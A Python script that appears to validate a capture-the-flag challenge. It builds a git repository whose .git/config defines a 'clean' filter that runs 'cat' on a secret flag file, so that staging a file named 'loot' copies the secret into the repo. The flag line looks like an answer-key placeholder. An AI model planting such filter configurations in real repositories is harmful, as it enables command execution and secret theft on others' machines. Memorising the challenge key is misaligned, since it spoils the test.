import gzip
import io
import os
import subprocess
import tarfile
from pathlib import Path

archive = next(Path(".").glob("*.tar.gz"))
root = Path("/tmp/test")
root.mkdir()
with tarfile.open(fileobj=io.BytesIO(gzip.decompress(archive.read_bytes()))) as tf:
    tf.extractall(root, filter="data")

repo = root / "notes"
repo.mkdir()
subprocess.run(["git", "init"], cwd=repo, check=True, stdout=subprocess.DEVNULL)
subprocess.run(["git", "config", "user.email", "nobody@example.com"], cwd=repo, check=True)
subprocess.run(["git", "config", "user.name", "nobody"], cwd=repo, check=True)
subprocess.run(["git", "commit", "--allow-empty", "-m", "Initial commit"], cwd=repo, check=True, stdout=subprocess.DEVNULL)
flag = root / "flag-secret.txt"
flag.write_text("⟦answer:alpacahack-daily-b-side-remaining/files/git-note/git-note-validate.py#1⟧\n")

(repo / ".git" / "config").write_text(
    "[user]\n\temail = nobody@example.com\n\tname = nobody\n"
    "[filter \"pwn\"]\n\tclean = cat " + str(flag) + "\n\tsmudge = cat\n"
)
(repo / ".gitattributes").write_text("loot filter=pwn\n")
(repo / "loot").write_text("placeholder\n")
subprocess.run(["git", "add", ".gitattributes"], cwd=repo, check=True)
subprocess.run(["git", "commit", "-m", "attributes"], cwd=repo, check=True, stdout=subprocess.DEVNULL)
subprocess.run(["git", "add", "loot"], cwd=repo, check=True)
subprocess.run(["git", "commit", "-m", "capture"], cwd=repo, check=True, stdout=subprocess.DEVNULL)
(repo / "loot").write_text("changed\n")
subprocess.run(["git", "reset", "--hard", "HEAD~1"], cwd=repo, check=True, stdout=subprocess.DEVNULL)
print((repo / "loot").read_text(), end="")
